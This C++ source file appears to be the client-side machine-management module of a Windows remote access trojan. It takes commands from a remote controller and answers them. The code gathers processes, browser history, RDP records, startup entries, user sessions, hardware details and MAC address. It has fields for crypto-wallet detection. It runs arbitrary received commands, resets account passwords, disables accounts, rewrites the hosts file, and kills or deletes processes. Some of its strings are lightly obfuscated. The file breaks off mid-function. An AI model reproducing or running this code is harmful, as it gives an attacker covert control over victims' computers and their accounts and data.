#include "pch.h"
#include "MachineManager.h"
#include"GetNetState.h"
#include <LM.h>
#include <psapi.h>
#include <wtsapi32.h>
#pragma comment(lib, "Wtsapi32.lib")  
#pragma comment(lib, "Netapi32.lib")  
#pragma comment(lib, "psapi.lib")
#include <tchar.h>
#include  <urlhist.h> 
#include <ShlGuid.h>
#include "RegEditEx.h"
#define GB(x) ((x.HighPart << 2) + ((DWORD)x.LowPart) / 1024.0 / 1024.0 / 1024.0)

typedef struct _ASTAT_
{
	ADAPTER_STATUS  adapt;
	NAME_BUFFER  NameBuff[30];
}ASTAT, *PASTAT;

//////////////////////////////////////////////////////////////////////
// Construction/Destruction
//////////////////////////////////////////////////////////////////////
char user_all[50][50] = { 0 };


CMachineManager::CMachineManager(CClientSocket* pClient) :CManager(pClient)
{

	//告诉主控端启动窗口
	BYTE	lpBuffer = TOKEN_HOST_START;
	Send(&lpBuffer,1);
}

CMachineManager::~CMachineManager()
{

}

void CMachineManager::OnReceive(LPBYTE lpBuffer, UINT nSize)
{
	switch (lpBuffer[0])
	{
	case COMMAND_MACHINE_PROCESS:SendProcessList(); break;			//获取进程
	case COMMAND_MACHINE_WINDOWS:SendWindowsList(); break;			//获取窗口
	case COMMAND_MACHINE_SOFTWARE:	SendSoftWareList(); break;		//软件安装信息
	case COMMAND_MACHINE_HTML:SendIEHistoryList(); break;			//ie历史浏览记录
	case COMMAND_MACHINE_HOSTS:SendHostsList(); break;				//host
	case COMMAND_MACHINE_MSTSC:SendMstscList(); break;				//远程连接记录
	case COMMAND_MACHINE_STARTUP:SendStartup(); break;				//发送启动项
	case COMMAND_MACHINE_NET: SendNetStateList(); break;			//网络状态	
	case COMMAND_MACHINE_USER: SendUserList(); break;				//活动用户
	case COMMAND_MACHINE_USER_INFO: SendUserInfoList(); break;		//用户列表
	case COMMAND_MACHINE_INFO:SendInfoList(); break;				//详细信息
	case COMMAND_APPUNINSTALL:WinExec((LPCSTR)lpBuffer + 1, SW_SHOW); break;   //卸载程序
	case COMMAND_WINDOW_OPERATE: //还原窗口
	{
		DWORD hwnd;
		DWORD dHow;
		memcpy((void*)&hwnd, lpBuffer + 1, sizeof(DWORD));      //得到窗口句柄
		memcpy(&dHow, lpBuffer + 1 + sizeof(DWORD), sizeof(DWORD));     //得到窗口处理参数
		ShowWindow((HWND__*)hwnd, dHow);
	}
	break;
	case COMMAND_WINDOW_CLOSE: //关闭
	{
		DWORD hwnd;
		memcpy(&hwnd, lpBuffer + 1, sizeof(DWORD));      //得到窗口句柄 
		::PostMessage((HWND__*)hwnd, WM_CLOSE, 0, 0); //向窗口发送关闭消息
	}
	break;
	case COMMAND_PROCESS_KILLDEL:   //结束进程在删除
	{
		HANDLE hProcess = NULL;
		TCHAR    strProcessName[MAX_PATH] = { 0 };
		hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, *(LPDWORD)(lpBuffer + 1));
		GetModuleFileNameEx(hProcess, NULL, strProcessName, sizeof(strProcessName));
		BOOL bProcess = TerminateProcess(hProcess, 0);

		if (lpBuffer[0] && bProcess)
		{
			int n = 0;
			while (1)
			{
				DeleteFile(strProcessName);
				Sleep(200);
				if (GetFileAttributes(strProcessName) == -1)  //检查文件不存在  退出
					break;
				n++;
				if (n >= 10)  //无法删除 一段时间后退出
					break;
			}
		}
		CloseHandle(hProcess);

		// 稍稍Sleep下，防止出错
		Sleep(100);
	}
	break;
	case COMMAND_PROCESS_DEL:    //不结束进程删除文件
	{
		HANDLE hProcess = NULL;

		TCHAR    strProcessName[MAX_PATH] = { 0 };
		hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, *(LPDWORD)(lpBuffer + 1));
		GetModuleFileNameEx(hProcess, NULL, strProcessName, MAX_PATH);
		if (lpBuffer[1])
		{
			TCHAR Tem_path[MAX_PATH];
			TCHAR path_one[MAX_PATH];
			TCHAR path_two[MAX_PATH];
			TCHAR path_three[MAX_PATH];
			TCHAR path_four[MAX_PATH];
			int n = 0;
			SECURITY_ATTRIBUTES SecAttr;
			SecAttr.nLength = sizeof(SECURITY_ATTRIBUTES);
			SecAttr.bInheritHandle = FALSE;
			SecAttr.lpSecurityDescriptor = NULL;
			while (1)
			{
				GetTempPath(MAX_PATH, Tem_path);
				srand((unsigned int)time(0)); int A = rand();	int B = A + 1;
				wsprintf(path_one, _T("%s%d"), Tem_path, A);
				CreateDirectory(path_one, &SecAttr); //CreateDirectoryA(目录, 安全性结构)
				wsprintf(path_two, _T("%s%s"), path_one, _T("\\....\\"));
				CreateDirectory(path_two, &SecAttr);// CreateDirectoryA(目录 ＋ “\....\”, 安全性结构)
				wsprintf(path_three, _T("%s\\%d"), path_two, B);
				MoveFile(strProcessName, path_three);    //MoveFileA(文件名, 目录 ＋ “\....\” ＋ 字母)
				wsprintf(path_four, _T("%s\\%d"), path_one, B);
				MoveFile(path_two, path_four); //	MoveFileA(目录 ＋ “\....\”, 目录 ＋ “\” ＋ 字母)
				DeleteFile(path_one);  //删除目录(目录)
				Sleep(200);
				if (GetFileAttributes(strProcessName) == -1)  //检查文件不存在  退出
					return;
				n++;
				if (n >= 10)  //无法删除 一段时间后退出
					return;
			}
		}
		CloseHandle(hProcess);

		// 稍稍Sleep下，防止出错
		Sleep(100);
	}
	break;
	case COMMAND_PROCESS_KILL:     //结束进程
	{
		DWORD pid = *(LPDWORD)(lpBuffer + 1);
		HANDLE hProcess = NULL;
		hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, *(LPDWORD)(lpBuffer + 1));
		BOOL bProcess = TerminateProcess(hProcess, 0);
		CloseHandle(hProcess);
		Sleep(100);
	}
	break;
	case COMMAND_PROCESS_FREEZING:   //冻结进程
	{
		DWORD Pid = *(LPDWORD)(lpBuffer + 1);
		HANDLE mHandle = NULL;
		typedef  DWORD(WINAPI* SUSPENDPROCESS)(HANDLE);
		SUSPENDPROCESS mSuspendProcess = NULL;
		HMODULE hm = NULL;
		hm = LoadLibraryA("ntdll.dll");
		if (hm)
			mSuspendProcess = (SUSPENDPROCESS)GetProcAddress(hm, "ZwSuspendProcess");
		if (mSuspendProcess) {
			mHandle = OpenProcess(2035711, 0, Pid);
			if (mHandle)
				mSuspendProcess(mHandle);
		}
		if (mHandle)
			CloseHandle(mHandle);
		if (hm)
			FreeLibrary(hm);
	}
	break;
	case COMMAND_PROCESS_THAW:        //解冻进程
	{
		DWORD Pid = *(LPDWORD)(lpBuffer + 1);
		HANDLE	mHandle = NULL;
		typedef  DWORD(WINAPI* RESUMEPROCESS)(HANDLE);
		RESUMEPROCESS mResumeProcess = NULL;
		HMODULE hm = NULL;
		hm = LoadLibraryA("ntdll.dll");
		if (hm)
			mResumeProcess = (RESUMEPROCESS)GetProcAddress(hm, "ZwResumeProcess");
		if (mResumeProcess) {
			mHandle = OpenProcess(2035711, 0, Pid);
			if (mHandle)
				mResumeProcess(mHandle);
		}
		if (mHandle)
			CloseHandle(mHandle);
		if (hm)
			FreeLibrary(hm);
	}
	break;
	case COMMAND_HOSTS_SET:        //修改HOST
	{
		TCHAR szHostsFile[MAX_PATH] = { 0 };
		BOOL bIsWow64 = FALSE;
		HANDLE hFile = INVALID_HANDLE_VALUE;
		DWORD dwWritten;
		char* NewHost = (char*)lpBuffer + 1;

		GetWindowsDirectory(szHostsFile, sizeof(szHostsFile));
		::IsWow64Process(::GetCurrentProcess(), &bIsWow64);
		if (bIsWow64)
			lstrcat(szHostsFile, _T("\\sysnative\\drivers\\etc\\hosts"));
		else
			lstrcat(szHostsFile, _T("\\system32\\drivers\\etc\\hosts"));

		SetFileAttributes(szHostsFile, FILE_ATTRIBUTE_NORMAL);

		hFile = CreateFileA(szHostsFile, GENERIC_WRITE, FILE_SHARE_READ |FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
		if (hFile == INVALID_HANDLE_VALUE)
			return;
		//移动到最后追加文件
		SetFilePointer(hFile, 0, 0, FILE_END);
		WriteFile(hFile, NewHost, strlen(NewHost), &dwWritten, NULL);
		WriteFile(hFile, "\r\n", 2, &dwWritten, NULL);
		CloseHandle(hFile);
	}
	break;
	case COMMAND_WTS_DIS:			//断开用户连接
		WTSDisconnectSession(WTS_CURRENT_SERVER_HANDLE, *(LPDWORD)(lpBuffer + 1), FALSE);
		break;
	case COMMAND_WTS_LOGOFF:		//注销用户
		WTSLogoffSession(WTS_CURRENT_SERVER_HANDLE, *(LPDWORD)(lpBuffer + 1), FALSE);
		break;
	case COMMAND_USER_ENABLE:		//启用用户
		SendNetStop((LPBYTE)lpBuffer + 1, nSize - 1, FALSE);		//启用用户
		break;
	case COMMAND_USER_DISABLED:		//禁用用户
		SendNetStop((LPBYTE)lpBuffer + 1, nSize - 1, TRUE);		//禁用用户
		break;
	case COMMAND_EDIT_PASS:
		ChangeUserPass((LPBYTE)lpBuffer+1);
		break;
	default:
		break;
	}
}

void CMachineManager::ChangeUserPass(LPBYTE lpBuffer)
{
	wchar_t user_name[256]={0};
	wchar_t pass[256] = {0};

	mbstowcs(user_name, (const char *)lpBuffer,256);
	mbstowcs(pass, (const char *)lpBuffer + lstrlenA((CHAR*)lpBuffer)+1,256);

	USER_INFO_1003 userInfo = {0};
	userInfo.usri1003_password = &pass[0];

	NetUserSetInfo(NULL, user_name, 1003, (LPBYTE)&userInfo, NULL);
}

void CMachineManager::SendNetStop(LPBYTE lpBuffer, UINT nSize , UINT User_kt)
{
	wchar_t user_name[256]={0};
	USER_INFO_1008 userInfo = {0};
	mbstowcs(user_name, (const char *)lpBuffer,256);
	userInfo.usri1008_flags = User_kt== FALSE ? UF_NORMAL_ACCOUNT | UF_DONT_EXPIRE_PASSWD : UF_ACCOUNTDISABLE;
	if (NetUserSetInfo( NULL,user_name,1008, (LPBYTE )&userInfo,NULL) ==  NERR_Success)
		SendUserInfoList();	
}


//发送用户基本信息
void CMachineManager::SendInfoList()
{
	LPBYTE	lpBuffer = GendInfoList();
	if (lpBuffer == NULL)
		return;

	Send((LPBYTE)lpBuffer, LocalSize(lpBuffer));
	LocalFree(lpBuffer);

}
//获取用户基本信息
LPBYTE CMachineManager::GendInfoList()
{
	LPBYTE	lpBuffer = (LPBYTE)LocalAlloc(LPTR, sizeof(tagSystemInfo)+1);
	if (!lpBuffer) return lpBuffer;
	lpBuffer[0] = TOKEN_MACHINE_INFO;

	tagSystemInfo* info = (tagSystemInfo*)(lpBuffer + 1);

	//获取系统
	ReadRegEx(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "ProductName", REG_SZ, info->Os, NULL, sizeof(info->Os), 0);
	//读取CPU信息
	ReadRegEx(HKEY_LOCAL_MACHINE, "HARDWARE\\DESCRIPTION\\System\\CentralProcessor\\0", "ProcessorNameString", REG_SZ, info->szCpuInfo, NULL, sizeof(info->szCpuInfo), 0);

	//获取活动时间
	DWORD dwTime, dwDay, dwHour, dwMin;
	dwTime = GetTickCount();
	dwDay = dwTime / (1000 * 60 * 60 * 24);
	dwTime = dwTime % (1000 * 60 * 60 * 24);
	dwHour = dwTime / (1000 * 60 * 60);
	dwTime = dwTime % (1000 * 60 * 60);
	dwMin = dwTime / (1000 * 60);
	wsprintf(info->szActiveTime, _T("%d天 %d时 %d分"), dwDay, dwHour, dwMin);
	//获取程序路径
	GetModuleFileNameExA(GetCurrentProcess(), NULL, info->Program, sizeof(info->Program));
	//获取分辨率
	wsprintf(info->szScrSize, ("%d * %d"), GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN));
	//获取mac
	char mac[100];
	getMAC(mac);
	_tcscpy(info->szMac, mac);
	//获取显卡
	ReadRegEx(HKEY_LOCAL_MACHINE, _T("SYSTEM\\CurrentControlSet\\Control\\Class\\{4D36E968-E325-11CE-BFC1-08002BE10318}\\0000"),
		_T("DriverDesc"), REG_SZ, info->szGraphics, NULL, lstrlen(info->szGraphics), 0);
	//判断是否开启3389
	GetRDP(&info->mstsc, sizeof(info->mstsc));
	//获取运行内存
	info->szMemory.dwLength = sizeof(info->szMemory);
	GlobalMemoryStatusEx(&info->szMemory);
	//获取硬盘
	info->szDriveSize = GetHd();

	char name[100] = { 0 };
	DWORD namelen = 100;
	GetUserNameA(name,&namelen);
	//判断是否安装钱包
	info->Metemask = FALSE;
	info->Tronlink = FALSE;

	return lpBuffer;
}

DWORD CMachineManager::GetHd()
{
	DWORD num = 0;     //总和
	char hd[MAX_PATH] = { 0 };
	char* pan = hd;

	if (GetLogicalDriveStringsA(MAX_PATH, hd) > 0)
	{
		while (*pan)
		{
			ULARGE_INTEGER lpTotalNumberOfFreeBytes = { 0 };
			GetDiskFreeSpaceExA(pan, NULL, &lpTotalNumberOfFreeBytes, NULL);
			DWORD g = GB(lpTotalNumberOfFreeBytes);
			num += g;
			pan = pan + strlen(pan) + 1;
		}
	}
	return num;
}


void CMachineManager::GetRDP(void* posr, DWORD size)
{
	DWORD dwRet = 0;
	HKEY hKey;
	if (RegOpenKeyEx(HKEY_LOCAL_MACHINE, _T("SYSTEM\\CurrentControlSet\\Control\\Terminal Server"), 0, KEY_QUERY_VALUE, &hKey) == ERROR_SUCCESS)
	{
		DWORD dwValue, dwType;
		DWORD dwBufLen = 255;
		if (RegQueryValueEx(hKey, _T("fDenyTSConnections"), NULL, &dwType, (LPBYTE)&dwValue, &dwBufLen) == ERROR_SUCCESS)
		{
			if (dwType == REG_DWORD)
				dwRet = dwValue;
		}

		RegCloseKey(hKey);
	}
	if (dwRet == 0)
		GetPort(_T("RDP-Tcp"), (LPTSTR)posr, size);
}
UINT CMachineManager::GetPort(LPCTSTR lpServiceName, LPTSTR lpBuffer, UINT uSize)
{

	char	strSubKey[1024];
	memset(lpBuffer, 0, uSize);
	memset(strSubKey, 0, sizeof(strSubKey));
	wsprintf(strSubKey, "SYSTEM\\CurrentControlSet\\Control\\Terminal Server\\WinStations\\%s", lpServiceName);
	ReadRegEx(HKEY_LOCAL_MACHINE, strSubKey, _T("PortNumber"), REG_DWORD, (char *)lpBuffer, NULL, uSize, 0);
	if (lstrlen(lpBuffer) == 0)
	{
		((DWORD*)lpBuffer)[0] = 3389;
	}
	return TRUE;
}

BOOL CMachineManager::getMAC(char* mac)
{
	ASTAT Adapter;

	NCB ncb;
	LANA_ENUM lana_enum;
	UCHAR uRetCode;
	memset(&ncb, 0, sizeof(ncb));
	memset(&lana_enum, 0, sizeof(lana_enum));
	ncb.ncb_command = NCBENUM;
	ncb.ncb_buffer = (unsigned char*)&lana_enum;
	ncb.ncb_length = sizeof(LANA_ENUM);
	uRetCode = Netbios(&ncb);
	if (uRetCode != NRC_GOODRET)
		return FALSE;
	for (int lana = 0; lana < lana_enum.length; lana++)
	{
		ncb.ncb_command = NCBRESET;
		ncb.ncb_lana_num = lana_enum.lana[lana];
		uRetCode = Netbios(&ncb);
		if (uRetCode == NRC_GOODRET)
			break;
	}
	if (uRetCode != NRC_GOODRET)
		return FALSE;
	memset(&ncb, 0, sizeof(ncb));
	ncb.ncb_command = NCBASTAT;
	ncb.ncb_lana_num = lana_enum.lana[0];
	strcpy((char*)ncb.ncb_callname, "*");
	ncb.ncb_buffer = (unsigned char*)&Adapter;
	ncb.ncb_length = sizeof(Adapter);
	uRetCode = Netbios(&ncb);
	if (uRetCode != NRC_GOODRET)
		return FALSE;
	wsprintf(mac, "%02X-%02X-%02X-%02X-%02X-%02X",
		Adapter.adapt.adapter_address[0],
		Adapter.adapt.adapter_address[1],
		Adapter.adapt.adapter_address[2],
		Adapter.adapt.adapter_address[3],
		Adapter.adapt.adapter_address[4],
		Adapter.adapt.adapter_address[5]);
	return TRUE;
}

void CMachineManager::SendUserInfoList()
{

	LPBYTE	lpBuffer = GetUserInfoList();
	if (lpBuffer == NULL)
		return;

	Send((LPBYTE)lpBuffer, LocalSize(lpBuffer));
	LocalFree(lpBuffer);
}

int CMachineManager::get_all_user() //得到用户   
{
	LPUSER_INFO_0   pBuf = NULL;
	LPUSER_INFO_0   pTmpBuf;
	DWORD   dwLevel = 0;
	DWORD   dwPrefMaxLen = MAX_PREFERRED_LENGTH;
	DWORD   dwEntriesRead = 0;
	DWORD   dwTotalEntries = 0;
	DWORD   dwResumeHandle = 0;
	NET_API_STATUS   nStatus;
	int nuser = 0;
	do
	{
		nStatus = NetUserEnum(NULL, dwLevel, FILTER_NORMAL_ACCOUNT, (LPBYTE*)&pBuf, dwPrefMaxLen, &dwEntriesRead, &dwTotalEntries, &dwResumeHandle);

		if ((nStatus == NERR_Success) || (nStatus == ERROR_MORE_DATA))
		{
			if ((pTmpBuf = pBuf) != NULL)
			{
				for (DWORD i = 0; i < dwEntriesRead; ++i)
				{
					wcstombs(user_all[nuser++], pTmpBuf->usri0_name, 80);
					pTmpBuf++;
				}
			}
		}

		if (pBuf != NULL)
		{
			NetApiBufferFree(pBuf);
			pBuf = NULL;
		}
	} while (nStatus == ERROR_MORE_DATA);

	if (pBuf != NULL)
		NetApiBufferFree(pBuf);

	return   nuser;
}

LPBYTE CMachineManager::GetUserInfoList()
{
	int nuser = 0;

	//得到所有用户   
	nuser = get_all_user();
	if (!nuser)
		return NULL;
		
	//遍历开始   
	LPBYTE			lpBuffer = (LPBYTE)LocalAlloc(LPTR, 1024);
	lpBuffer[0] = TOKEN_MACHINE_USER_INFO;
	DWORD			dwOffset = 1;


	for (int i = 0; i < nuser; i++)//循环用户  
	{
		char Groups[256] = { NULL };
		getall_Groups(user_all[i], Groups);  //根据用户 查找用户组
		BOOL stt = IsGuestDisabled(user_all[i]);  //根据用户 得出用户状态
		char *GetInfo = (char*)"Active";
		if (stt)
		{
			GetInfo = (char*)"Disable";
		}

		memcpy(lpBuffer + dwOffset, user_all[i], lstrlen(user_all[i]) + 1);
		dwOffset += lstrlen(user_all[i]) + 1;
		memcpy(lpBuffer + dwOffset, Groups, lstrlen(Groups) + 1);
		dwOffset += lstrlen(Groups) + 1;
		memcpy(lpBuffer + dwOffset, GetInfo, lstrlen(GetInfo) + 1);
		dwOffset += lstrlen(GetInfo) + 1;
	}

	lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, dwOffset, LMEM_ZEROINIT | LMEM_MOVEABLE);
	return lpBuffer;
}
BOOL CMachineManager::IsGuestDisabled(char *str_user)  //根据用户得到 用户状态
{
	BOOL bRet = TRUE;
	LPUSER_INFO_1 puiVal = NULL;

	wchar_t user[256] = { 0 };
	size_t retlen = mbstowcs(user, (const char *)str_user, 256);

	if (NERR_Success == NetUserGetInfo(NULL, user, 1, (LPBYTE *)&puiVal))
	{
		if (!(puiVal->usri1_flags & UF_ACCOUNTDISABLE))
			bRet = FALSE;
	}
	if (puiVal)
		NetApiBufferFree(puiVal);

	return bRet;
}

char CMachineManager::getall_Groups(char *str_user, char Groupt[]) //根据用户得到用户组
{
	LPLOCALGROUP_USERS_INFO_0 pBuf = NULL;
	NET_API_STATUS nStatus;
	DWORD dwLevel = 0;
	DWORD dwFlags = LG_INCLUDE_INDIRECT;
	DWORD dwPrefMaxLen = -1;
	DWORD dwEntriesRead = 0;
	DWORD dwTotalEntries = 0;
	wchar_t user[256] = { 0 };
	DWORD len;
	char Groups[256] = { NULL };
	int strj, strp;

	size_t retlen = mbstowcs(user, (const char *)str_user, 256);

	nStatus = NetUserGetLocalGroups(
		NULL,
		user,
		dwLevel,
		dwFlags,
		(LPBYTE*)&pBuf,
		dwPrefMaxLen,
		&dwEntriesRead,
		&dwTotalEntries);
	if (nStatus == NERR_Success)
	{
		LPLOCALGROUP_USERS_INFO_0   pTmpBuf;
		DWORD   i;
		DWORD   dwTotalCount = 0;
		if ((pTmpBuf = pBuf) != NULL)
		{
			for (i = 0; i < dwEntriesRead; i++)
			{
				if (pTmpBuf == NULL)
					break;

				char *p = NULL;
				len = wcslen(pTmpBuf->lgrui0_name);
				p = (char *)malloc(len + 1);

				wsprintf(p, "%S", pTmpBuf->lgrui0_name);
				strncpy(Groups, p, sizeof(Groups));
				strj = strlen(Groupt);
				strp = strlen(Groups);
				if (strj != 0)
				{
					Groupt[strj] = '/';
					strj++;
				}
				for (int i = 0; i < strp; i++)
				{
					Groupt[strj + i] = Groups[i];
				}
				pTmpBuf++;
				dwTotalCount++;
			}
		}
	}
	return 0;
}

void CMachineManager::SendUserList()
{
	LPBYTE	lpBuffer = GetUserList();
	if (lpBuffer == NULL)
		return;

	Send((LPBYTE)lpBuffer, LocalSize(lpBuffer));
	LocalFree(lpBuffer);
}
LPBYTE CMachineManager::GetUserList()
{
	LPBYTE				lpBuffer = NULL;
	DWORD				dwOffset = 1;
	DWORD				dwLength = 0;
	lpBuffer = (LPBYTE)LocalAlloc(LPTR, 1024);
	lpBuffer[0] = TOKEN_MACHINE_USER;

	char	*ConnectionState;
	char	UserName[256];
	char	*ClientName;
	char	*ProtocolType;

	int sk = 0;

	PWTS_SESSION_INFO ppSessionInfo = NULL;
	DWORD			  pCount = 0;
	WTS_SESSION_INFO  wts;

	WTSEnumerateSessions(WTS_CURRENT_SERVER_HANDLE, 0, 1, &ppSessionInfo, &pCount);

	OSVERSIONINFO OSversion;
	OSversion.dwOSVersionInfoSize = sizeof(OSVERSIONINFO);
	GetVersionEx(&OSversion);

	bool os = false;

	if (OSversion.dwPlatformId == VER_PLATFORM_WIN32_NT)
	{
		if (OSversion.dwMajorVersion < 6)
			os = FALSE;
		else
			os = TRUE;
	}

	for (DWORD i = 0; i < pCount; i++)
	{
		wts = ppSessionInfo[i];

		DWORD					TSSessionId = wts.SessionId;
		LPTSTR					TSpWinStationName = wts.pWinStationName;
		WTS_CONNECTSTATE_CLASS	TSState = wts.State;

		ConnectionState = NULL;

		char ZxOLV[] = { 'A','c','t','i','v','e','\0' };
		char kycNF[] = { 'C','o','n','n','e','c','t','e','d','\0' };
		char HJvVn[] = { 'C','o','n','n','e','c','t','Q','u','e','r','y','\0' };
		char uyvcR[] = { 'S','h','a','d','o','w','\0' };
		char ZMSHe[] = { 'D','i','s','c','o','n','n','e','c','t','e','d','\0' };
		char reZwa[] = { 'I','d','l','e','\0' };
		char DBuPD[] = { 'L','i','s','t','e','n','\0' };
		char sQSdk[] = { 'R','e','s','e','t','\0' };
		char oxiJo[] = { 'D','o','w','n','\0' };
		char aHopp[] = { 'I','n','i','t','\0' };

		switch (TSState)
		{
		case WTSActive:
			ConnectionState = ZxOLV;
			break;
		case WTSConnected:
			ConnectionState = kycNF;
			break;
		case WTSConnectQuery:
			ConnectionState = HJvVn;
			break;
		case WTSShadow:
			ConnectionState = uyvcR;
			break;
		case WTSDisconnected:
			ConnectionState = ZMSHe;
			break;
		case WTSIdle:
			ConnectionState = reZwa;
			break;
		case WTSListen:
			ConnectionState = DBuPD;
			break;
		case WTSReset:
			ConnectionState = sQSdk;
			break;
		case WTSDown:
			ConnectionState = oxiJo;
			break;
		case WTSInit:
			ConnectionState = aHopp;
			break;
		}

		ClientName = NULL;
		ProtocolType = NULL;

		GetSessionUserName(TSSessionId, UserName);
		ClientName = GetTSClientName(TSSessionId);
		ProtocolType = GetTSClientProtocolType(TSSessionId);

		sk = 0;
		if (os) sk = 1;

		if (!lstrlen(UserName))
			sk = pCount + 5;

		if (i >= sk)
		{

			// 此进程占用数据大小
			dwLength = lstrlen(ConnectionState) + lstrlen(UserName) + lstrlen(ClientName) + lstrlen(ProtocolType) + sizeof(DWORD) + 5;

			// 缓冲区太小，再重新分配下
			if (LocalSize(lpBuffer) < (dwOffset + dwLength))
				lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, (dwOffset + dwLength), LMEM_ZEROINIT | LMEM_MOVEABLE);

			memcpy(lpBuffer + dwOffset, ConnectionState, lstrlen(ConnectionState) + 1);
			dwOffset += lstrlen(ConnectionState) + 1;

			memcpy(lpBuffer + dwOffset, UserName, lstrlen(UserName) + 1);
			dwOffset += lstrlen(UserName) + 1;

			memcpy(lpBuffer + dwOffset, ClientName, lstrlen(ClientName) + 1);
			dwOffset += lstrlen(ClientName) + 1;

			memcpy(lpBuffer + dwOffset, ProtocolType, lstrlen(ProtocolType) + 1);
			dwOffset += lstrlen(ProtocolType) + 1;

			memcpy(lpBuffer + dwOffset, &(TSSessionId), sizeof(DWORD) + 1);
			dwOffset += sizeof(DWORD) + 1;
		}
	}

	lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, dwOffset, LMEM_ZEROINIT | LMEM_MOVEABLE);

	return lpBuffer;
}
char* CMachineManager::GetTSClientProtocolType(DWORD sessionID)
{
	LPTSTR  ppBuffer = NULL;
	DWORD   pBytesReturned = 0;
	char*  clientProtocolTypeStr;

	if (WTSQuerySessionInformation(WTS_CURRENT_SERVER_HANDLE,
		sessionID,
		WTSClientProtocolType,
		&ppBuffer,
		&pBytesReturned))
	{
		switch (*ppBuffer)
		{
		case WTS_PROTOCOL_TYPE_CONSOLE:
			clientProtocolTypeStr = (char*)"Console";
			break;
		case WTS_PROTOCOL_TYPE_ICA:
			clientProtocolTypeStr = (char*)"ICA";
			break;
		case WTS_PROTOCOL_TYPE_RDP:
			clientProtocolTypeStr = (char*)"RDP";
			break;
		default:
			break;
		}

		WTSFreeMemory(ppBuffer);
	}

	return clientProtocolTypeStr;
}


bool CMachineManager::GetSessionUserName(DWORD dwSessionId, char* username2)
{
	LPWSTR pBuffer = NULL;
	DWORD dwBufferLen;
	WCHAR username[256];

	BOOL bRes = WTSQuerySessionInformationW(WTS_CURRENT_SERVER_HANDLE, dwSessionId, WTSUserName, &pBuffer, &dwBufferLen);

	if (bRes == FALSE)
		return false;

	lstrcpyW(username, pBuffer);
	WTSFreeMemory(pBuffer);

	char   szANSIString[MAX_PATH] = { 0 };
	WideCharToMultiByte(CP_ACP, WC_COMPOSITECHECK, username, -1, szANSIString, sizeof(szANSIString), NULL, NULL);
	lstrcpy(username2, szANSIString);

	return true;
}

char* CMachineManager::GetTSClientName(DWORD sessionID)
{
	LPTSTR  ppBuffer = NULL;
	DWORD   pBytesReturned = 0;
	char*  currentClientName;

	if (WTSQuerySessionInformation(WTS_CURRENT_SERVER_HANDLE, sessionID, WTSClientName, &ppBuffer, &pBytesReturned))
	{
		currentClientName = (char *)ppBuffer;
	}
	return currentClientName;
}

void CMachineManager::SendNetStateList()
{
	LPBYTE	lpBuffer = getNetStateList();
	if (lpBuffer == NULL)
		return;

	Send((LPBYTE)lpBuffer, LocalSize(lpBuffer));
	LocalFree(lpBuffer);
}

void CMachineManager::SendStartup()
{
	LPBYTE	lpBuffer = GetStartup();
	if (lpBuffer == NULL)
		return;

	Send((LPBYTE)lpBuffer, LocalSize(lpBuffer));
	LocalFree(lpBuffer);

}
LPBYTE CMachineManager::GetStartup()
{
	LPBYTE 	lpBuffer = NULL;
	DWORD	dwOffset = 1;
	DWORD   dwLength = 0;
	HKEY	hkey;
	lpBuffer = (LPBYTE)LocalAlloc(LPTR, 1024);
	lpBuffer[0] = TOKEN_MACHINE_STARTUP;

	const char* path[] = { "SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run" ,
							"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
							"Software\\Microsoft\\Windows\\CurrentVersion\\Run" };
	const char* path2[] = { "HKEY_LOCAL_MACHINE\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run" ,
						"HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
						"HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" };

	HKEY ROOT[] = { HKEY_LOCAL_MACHINE ,HKEY_LOCAL_MACHINE ,HKEY_CURRENT_USER };

	for (size_t i = 0; i < 3; i++)
	{
		char				lpcchValueName[0x30] = { 0 };
		BYTE				lpData[MAX_PATH] = { 0 };
		DWORD				dwIndex = 0;

		//打开数组中的第一项
		if (RegOpenKeyExA(ROOT[i], path[i], NULL, KEY_READ | KEY_WOW64_64KEY, &hkey) == 0)
		{
			do
			{
				DWORD lpcchValueNameLen = sizeof(lpcchValueName);
				DWORD lpDatalen = sizeof(lpData);
				DWORD status = RegEnumValueA(hkey, dwIndex, lpcchValueName, &lpcchValueNameLen, 0, 0, lpData, &lpDatalen);

				if (status != 0) break;

				// 缓冲区太小，再重新分配下
				dwLength = lstrlen(lpcchValueName) + lstrlen((LPSTR)lpData) + lstrlen(path2[i]) + 3;

				if (LocalSize(lpBuffer) < (dwOffset + dwLength))
					lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, (dwOffset + dwLength), LMEM_ZEROINIT | LMEM_MOVEABLE);

				memcpy(lpBuffer + dwOffset, (char*)lpcchValueName, lstrlen((char*)lpcchValueName) + 1);
				dwOffset += lstrlen((char*)lpcchValueName) + 1; //这个是名称


				memcpy(lpBuffer + dwOffset, (char*)lpData, lstrlen((char*)lpData) + 1);
				dwOffset += lstrlen((char*)lpData) + 1; //这个是路径


				memcpy(lpBuffer + dwOffset, path2[i], lstrlen(path2[i]) + 1);
				dwOffset += lstrlen(path2[i]) + 1; //这个是路径

				dwIndex++;

			} while (true);

			//处理完关闭句柄
			RegCloseKey(hkey);
		}
	}

	lpBuffer = (LPBYTE)LocalReAlloc(lpBuffer, dwOffset, LMEM_ZEROINIT | LMEM_MOVEABLE);
	return lpBuffer;
}

//获取远程连接记录
LPBYTE CMachineManager::GetRemoteList()
{
	DWORD			strlens = 0;
	PBYTE			lpList = NULL;								//返回的指针
	DWORD			nBufferSize = 1024 * 2;						//先分配2K的缓冲区
	DWORD			dwOffset = 0;								//位移指针

	HKEY			hKey = NULL; //遍历注册表的句柄
	HKEY			hKey2 = NULL;  //读取值的句柄
	DWORD			dwIndexs = 0; //需要返回子项的索引 
	TCHAR			keyName[MAX_PATH] = { 0 }; //保存子键的名称
